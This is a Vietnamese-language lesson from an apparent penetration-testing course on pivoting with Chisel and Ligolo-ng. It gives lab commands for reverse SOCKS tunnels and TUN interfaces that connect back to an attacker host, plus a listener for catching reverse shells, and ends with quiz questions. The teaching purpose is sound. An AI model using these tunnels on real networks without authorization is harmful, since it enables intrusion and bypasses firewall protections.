# 4. Chisel & Ligolo-ng

<div class="muc-tieu">

**Sau bài này bạn sẽ:** biết dùng Chisel để dựng SOCKS khi máy pivot không có SSH, và dùng Ligolo-ng để "mang" cả mạng trong về như một card mạng ảo.

**Lab:** container pivoting (có sẵn `chisel` trong `/root/tools/`).

</div>

## Vì sao cần công cụ ngoài SSH

SSH tuyệt vời khi có sẵn và bạn có thông tin đăng nhập. Nhưng thực tế:

- Máy pivot là **Windows**, hoặc không chạy SSH server.
- Bạn chỉ có shell (vd qua lỗi web), không có tài khoản SSH.
- Bạn cần đi ngược qua firewall chỉ cho ra ngoài (reverse tunnel).

Khi đó bạn mang theo một *binary tĩnh* và tự dựng đường hầm. Hai lựa chọn phổ biến nhất: **Chisel** (dựng SOCKS qua HTTP/WebSocket) và **Ligolo-ng** (tạo card mạng ảo).

## Chisel: SOCKS reverse không cần SSH

Ý tưởng: bạn chạy `chisel server` trên **máy tấn công**; máy pivot chạy `chisel client` *nối ngược về* bạn và mở một SOCKS. Vì máy pivot chủ động nối ra, nó vượt được firewall kiểu "chỉ cho ra".

```bash
# (máy tấn công) dựng server, chế độ reverse
chisel server -p 8000 --reverse

# (máy pivot) nối ngược về và mở SOCKS trên server
./chisel client 10.77.10.5:8000 R:socks
#                │               └── R = reverse; mở SOCKS (mặc định cổng 1080) trên máy tấn công
#                └── địa chỉ máy tấn công
```

Sau đó dùng y như SOCKS ở [bài trước](/pivoting/socks): trỏ `proxychains` hoặc `curl --proxy socks5h://127.0.0.1:1080` vào đó.

### Thử trên lab

Lab có sẵn `chisel` trong `/root/tools/` của attacker. Bạn có thể đẩy nó sang jump (qua scp hoặc web server tạm) rồi dựng tunnel reverse, thay cho `ssh -D`:

```bash
# (attacker) đẩy chisel sang jump rồi chạy server
scp /root/tools/chisel dev@10.77.10.10:/tmp/chisel
chisel server -p 8000 --reverse &

# (trên jump) nối ngược về attacker, mở SOCKS
ssh dev@10.77.10.10 'nohup /tmp/chisel client 10.77.10.5:8000 R:socks >/dev/null 2>&1 &'

# (attacker) giờ dùng SOCKS 1080 như thường
curl --proxy socks5h://127.0.0.1:1080 http://10.77.20.20/
```

::: tip Luôn kiểm tra phiên bản và checksum
Khi mang binary vào môi trường thật, tải đúng phiên bản phát hành chính thức và đối chiếu checksum. Lab này ghim Chisel theo SHA-256 trong Dockerfile để bạn thấy cách làm. Đừng tải binary từ nguồn lạ.
:::

## Ligolo-ng: mang cả mạng về như card mạng ảo

Chisel cho bạn SOCKS — vẫn phải `proxychains` mọi lệnh, và SOCKS không gánh được mọi loại traffic. **Ligolo-ng** làm khác hẳn: nó tạo một **card mạng ảo (TUN)** trên máy bạn. Sau khi thêm route, cả dải mạng trong hiện ra như thể nối trực tiếp — bạn chạy `nmap`, `curl`, bất cứ công cụ nào *không cần proxychains*.

Mô hình: `proxy` chạy trên máy tấn công, `agent` chạy trên máy pivot và nối về proxy.

```bash
# (máy tấn công) chạy proxy với chứng chỉ tự ký
./proxy -selfcert
#   trong giao diện proxy, lấy vân tay chứng chỉ để agent tin tưởng:
ligolo-ng » certificate_fingerprint

# (máy pivot) chạy agent, nối ngược về proxy
./agent -connect 10.77.10.5:11601 -accept-fingerprint <vân_tay_ở_trên>
```

Trong giao diện proxy, sau khi agent kết nối:

```
ligolo-ng » session                              # chọn phiên của agent
ligolo-ng » interface_create --name ligolo       # tạo card mạng ảo
ligolo-ng » interface_add_route --name ligolo --route 10.77.20.0/24   # định tuyến mạng trong qua nó
[Agent] » tunnel_start --tun ligolo              # bật đường hầm
```

Giờ trên máy tấn công, `10.77.20.0/24` tới được *trực tiếp*:

```bash
nmap -sT 10.77.20.0/24          # không cần proxychains
curl http://10.77.20.20/
```

Phiên bản dùng khi viết trang này: Ligolo-ng **v0.9.3**. Cú pháp giao diện có thể đổi giữa các bản — luôn đối chiếu [tài liệu chính thức](https://docs.ligolo.ng/).

### Vài tính năng đáng nhớ của Ligolo-ng

- **Tới loopback của agent:** thêm route `240.0.0.1/32` qua card ligolo, rồi truy cập `240.0.0.1` để chạm `127.0.0.1` *của máy pivot* (giống `-L` tới loopback, nhưng tiện hơn).
- **Listener ngược:** `listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:4321 --tcp` để nhận reverse shell từ mạng trong về máy bạn.
- **Double pivot:** trên agent 1 mở `listener_add` trỏ về cổng `11601`, rồi agent 2 (ở mạng sâu hơn) nối tới agent 1. Mỗi agent thành một card mạng ảo riêng — quản lý nhiều tầng gọn hơn hẳn SOCKS lồng nhau.

## So sánh nhanh

| | SSH `-D` | Chisel | Ligolo-ng |
| --- | --- | --- | --- |
| Cần SSH server? | Có | Không | Không |
| Dạng truy cập | SOCKS (cần proxychains) | SOCKS (cần proxychains) | Card mạng ảo (dùng thẳng) |
| Gánh UDP/ICMP? | Không | Không | Có (qua TUN) |
| Nhiều tầng | Rối | Rối | Gọn (mỗi agent 1 card) |
| Phù hợp | Có sẵn tài khoản | Máy Windows/không SSH | Mạng nhiều tầng, cần nmap đầy đủ |

## Chứng minh

Trên lab, dựng lại truy cập tới web nội bộ (Flag 2) **bằng Chisel** thay cho `ssh -D`. Nếu bạn cài Ligolo-ng trên máy thật, thử lại với TUN interface và quét `10.77.20.0/24` bằng nmap không proxychains.

**Câu hỏi vì sao:** Vì sao Ligolo-ng quét được UDP/ICMP qua đường hầm còn SOCKS thì không?

::: details Đáp án
SOCKS là proxy ở tầng ứng dụng, chỉ hiểu các kết nối TCP (và một phần UDP associate hiếm khi dùng). Ligolo-ng tạo card mạng TUN ở tầng mạng (layer 3): nó chuyển *gói IP thô*, nên mọi giao thức chạy trên IP — TCP, UDP, ICMP — đều đi qua được như mạng thật.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Khi nào Chisel hữu ích hơn <code>ssh -D</code>?</p>
<ul class="mcq-opts">
<li>Khi cần mã hóa mạnh hơn SSH</li>
<li>Khi máy pivot đã có sẵn tài khoản SSH cho bạn</li>
<li data-correct="true">Khi máy pivot không có SSH server (vd Windows) hoặc bạn chỉ có một shell</li>
<li>Khi quét UDP</li>
</ul>
<div class="mcq-exp">

Bạn mang một binary tĩnh (chisel) và tự dựng SOCKS reverse, không cần SSH server trên pivot.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Khác biệt căn bản giữa SOCKS proxy và card mạng TUN (Ligolo-ng)?</p>
<ul class="mcq-opts">
<li data-correct="true">SOCKS ở tầng ứng dụng chỉ chuyển TCP; TUN ở tầng mạng chuyển gói IP thô (cả TCP/UDP/ICMP), dùng công cụ như mạng thật</li>
<li>SOCKS nhanh hơn TUN gấp 10 lần</li>
<li>TUN chỉ chạy trên Windows</li>
<li>Không có khác biệt thực tế</li>
</ul>
<div class="mcq-exp">

TUN cho mạng trong hiện ra như nối trực tiếp, không cần proxychains, và gánh được cả UDP/ICMP.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao chế độ <code>--reverse</code> của Chisel vượt được firewall "chỉ cho ra"?</p>
<ul class="mcq-opts">
<li>Vì nó dùng cổng 443</li>
<li data-correct="true">Vì máy pivot chủ động nối ra tới server của bạn, mà firewall không chặn kết nối do pivot khởi tạo</li>
<li>Vì nó mã hóa khiến firewall không thấy</li>
<li>Vì nó giả làm lưu lượng DNS</li>
</ul>
<div class="mcq-exp">

Firewall "chỉ cho ra" chặn kết nối *vào* nhưng cho kết nối *ra*; reverse để pivot khởi tạo kết nối.

</div>
</div>

→ Tiếp theo: [Phát hiện & phòng thủ](/pivoting/phong-thu)
